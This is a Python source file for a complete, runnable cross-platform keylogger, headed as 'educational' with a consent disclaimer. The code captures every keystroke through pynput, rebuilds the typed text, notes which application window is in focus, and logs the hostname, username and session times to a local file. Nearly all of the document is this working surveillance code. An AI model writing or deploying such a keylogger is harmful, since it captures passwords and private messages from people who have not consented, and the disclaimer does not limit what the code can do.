"""
Educational Keylogger MVP — Cross-Platform (Windows / Debian-Linux)

WARNING: This script is for EDUCATIONAL PURPOSES ONLY.
         Unauthorized use of keyloggers is illegal and unethical.
         Only run this on machines you own and with full consent.

Features:
  • OS detection  — adapts behaviour for Windows vs Linux (Debian)
  • Active window  — logs which application the user is typing in
  • Word buffer    — reconstructs readable words instead of raw key dumps
  • Readable log   — human-friendly, timestamped, structured output
  • Session banner — records OS, hostname, user, and session start/end
  • Configurable   — settings gathered in one place for easy tweaking
"""

import platform
import getpass
import socket
import os
import sys
import signal
import time
from datetime import datetime
from pynput.keyboard import Key, Listener

# ── Configuration ────────────────────────────────────────────────────────────
LOG_FILE          = "keylog.txt"       # Where keystrokes are written
LOG_SEPARATOR     = "─" * 72          # Visual separator in the log
FLUSH_INTERVAL    = 5                  # Seconds between forced file flushes
WORD_WRAP_LIMIT   = 80                 # Max chars per line before wrapping
EXIT_KEY          = Key.esc            # Key that stops the logger

# ── OS Detection ─────────────────────────────────────────────────────────────
def detect_system():
    """Return a dict of system information."""
    info = {
        "os_name":    platform.system(),        # 'Linux' or 'Windows'
        "os_release": platform.release(),
        "os_version": platform.version(),
        "machine":    platform.machine(),
        "hostname":   socket.gethostname(),
        "username":   getpass.getuser(),
    }

    # Friendly label
    if info["os_name"] == "Linux":
        # Try to grab the distro name (works on Debian / Ubuntu / etc.)
        try:
            import distro  # optional dependency
            info["distro"] = f"{distro.name()} {distro.version()}"
        except ImportError:
            # Fallback: read /etc/os-release manually
            info["distro"] = _read_os_release()
    elif info["os_name"] == "Windows":
        info["distro"] = f"Windows {info['os_release']}"
    else:
        info["distro"] = info["os_name"]

    return info


def _read_os_release():
    """Parse /etc/os-release on Linux to get a pretty distro name."""
    path = "/etc/os-release"
    if not os.path.isfile(path):
        return "Linux (unknown distro)"
    kv = {}
    with open(path) as f:
        for line in f:
            if "=" in line:
                k, v = line.strip().split("=", 1)
                kv[k] = v.strip('"')
    return kv.get("PRETTY_NAME", "Linux (unknown distro)")


# ── Active Window Detection ─────────────────────────────────────────────────
def _get_active_window_linux():
    """Get the title of the currently focused window on X11 Linux."""
    try:
        import subprocess
        # xdotool works reliably on X11-based Debian desktops
        out = subprocess.check_output(
            ["xdotool", "getactivewindow", "getwindowname"],
            stderr=subprocess.DEVNULL,
        )
        return out.decode().strip()
    except Exception:
        return None


def _get_active_window_windows():
    """Get the title of the currently focused window on Windows."""
    try:
        import ctypes
        user32 = ctypes.windll.user32
        hwnd = user32.GetForegroundWindow()
        length = user32.GetWindowTextLengthW(hwnd)
        buf = ctypes.create_unicode_buffer(length + 1)
        user32.GetWindowTextW(hwnd, buf, length + 1)
        return buf.value if buf.value else None
    except Exception:
        return None


def get_active_window(os_name):
    """Dispatch to the correct platform-specific implementation."""
    if os_name == "Linux":
        return _get_active_window_linux()
    elif os_name == "Windows":
        return _get_active_window_windows()
    return None


# ── Key → Readable String Mapping ───────────────────────────────────────────
# Time window (seconds) after a window switch during which Tab is suppressed
# (avoids logging Alt-Tab navigation noise)
TAB_SUPPRESS_WINDOW = 0.4

SPECIAL_KEY_MAP = {
    Key.space:     " ",
    Key.enter:     "\n",
    Key.tab:       "[TAB]",
    Key.backspace: "[BKSP]",
    Key.delete:    "[DEL]",
    Key.caps_lock: "",             # silent — no visible output
    Key.shift:     "",             # ignore lone modifier presses
    Key.shift_r:   "",
    Key.ctrl_l:    "",
    Key.ctrl_r:    "",
    Key.alt_l:     "",
    Key.alt_r:     "",
    Key.cmd:       "",
    Key.up:        "[↑]",
    Key.down:      "[↓]",
    Key.left:      "[←]",
    Key.right:     "[→]",
    Key.page_up:   "[PgUp]",
    Key.page_down: "[PgDn]",
    Key.home:      "[Home]",
    Key.end:       "[End]",
    Key.insert:    "[Ins]",
    Key.print_screen: "[PrtSc]",
    Key.num_lock:  "[NumLk]",
    Key.scroll_lock: "[ScrLk]",
}


def key_to_string(key):
    """Convert a pynput key object to a human-readable string."""
    if key in SPECIAL_KEY_MAP:
        return SPECIAL_KEY_MAP[key]
    try:
        return key.char if key.char else ""
    except AttributeError:
        # Function keys, media keys, etc.
        name = str(key).replace("Key.", "").upper()
        return f"[{name}]"


# ── Logger Class ─────────────────────────────────────────────────────────────
class KeyLogger:
    """Captures keystrokes and writes a human-readable log file."""

    def __init__(self, log_file=LOG_FILE):
        self.log_file = log_file
        self.sys_info = detect_system()
        self.os_name  = self.sys_info["os_name"]

        self._file = open(self.log_file, "a", encoding="utf-8")
        self._line_buf = ""             # current line of text
        self._last_window = None        # track window-focus changes
        self._last_window_time = 0.0    # timestamp of last window switch
        self._last_flush = time.time()
        self._start_time = datetime.now()

    # ── Session banners ──────────────────────────────────────────────────
    def _write_session_start(self):
        ts = self._start_time.strftime("%Y-%m-%d %H:%M:%S")
        banner = (
            f"\n{LOG_SEPARATOR}\n"
            f"  SESSION START : {ts}\n"
            f"  System        : {self.sys_info['distro']} ({self.sys_info['machine']})\n"
            f"  Hostname      : {self.sys_info['hostname']}\n"
            f"  User          : {self.sys_info['username']}\n"
            f"{LOG_SEPARATOR}\n\n"
        )
        self._file.write(banner)
        self._file.flush()

    def _write_session_end(self):
        end_time = datetime.now()
        duration = end_time - self._start_time
        mins, secs = divmod(int(duration.total_seconds()), 60)
        hrs, mins  = divmod(mins, 60)
        ts = end_time.strftime("%Y-%m-%d %H:%M:%S")
        banner = (
            f"\n\n{LOG_SEPARATOR}\n"
            f"  SESSION END   : {ts}\n"
            f"  Duration      : {hrs:02d}:{mins:02d}:{secs:02d}\n"
            f"{LOG_SEPARATOR}\n"
        )
        self._flush_line()
        self._file.write(banner)
        self._file.flush()

    # ── Window tracking ──────────────────────────────────────────────────
    def _check_window(self):
        """If the active window changed, emit a header line."""
        window = get_active_window(self.os_name)
        if window and window != self._last_window:
            self._flush_line()
            ts = datetime.now().strftime("%H:%M:%S")
            header = f"\n[{ts}]  ▸ {window}\n"
            self._file.write(header)
            self._last_window = window
            self._last_window_time = time.time()

    # ── Buffer management ────────────────────────────────────────────────
    def _flush_line(self):
        """Write the current text buffer to disk."""
        if self._line_buf:
            self._file.write(self._line_buf)
            self._line_buf = ""

    def _periodic_flush(self):
        """Force a disk flush every FLUSH_INTERVAL seconds."""
        now = time.time()
        if now - self._last_flush >= FLUSH_INTERVAL:
            self._flush_line()
            self._file.flush()
            self._last_flush = now

    # ── Listener callbacks ───────────────────────────────────────────────
    def _on_press(self, key):
        self._check_window()

        text = key_to_string(key)
        if not text:
            return  # ignore lone modifiers

        # Suppress Tab presses that are just Alt-Tab window switching
        if text == "[TAB]":
            if time.time() - self._last_window_time < TAB_SUPPRESS_WINDOW:
                return  # likely Alt-Tab, skip it

        if text == "\n":
            self._line_buf += "\n"
            self._flush_line()
        elif text == "[BKSP]":
            # Simulate backspace: silently remove last char from buffer
            if self._line_buf and self._line_buf[-1] not in ("\n",):
                self._line_buf = self._line_buf[:-1]
            # If buffer is empty, silently ignore — don't print [BKSP]
        else:
            self._line_buf += text

        self._periodic_flush()

    def _on_release(self, key):
        if key == EXIT_KEY:
            return False  # stop listener

    # ── Main entry point ─────────────────────────────────────────────────
    def start(self):
        """Start capturing keystrokes."""
        self._write_session_start()

        # Gracefully handle Ctrl-C as well
        def _sigint_handler(sig, frame):
            self.stop()
            sys.exit(0)

        signal.signal(signal.SIGINT, _sigint_handler)

        print(
            f"🔑  Keylogger running on {self.sys_info['distro']}\n"
            f"    Logging to   : {os.path.abspath(self.log_file)}\n"
            f"    Stop with    : Esc key  (or Ctrl-C)\n"
        )

        with Listener(on_press=self._on_press, on_release=self._on_release) as listener:
            listener.join()

        self.stop()

    def stop(self):
        """Clean up and close the log file."""
        self._write_session_end()
        self._file.close()
        print("✅  Keylogger stopped. Log saved to:", os.path.abspath(self.log_file))


# ── Entry Point ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
    logger = KeyLogger()
    logger.start()
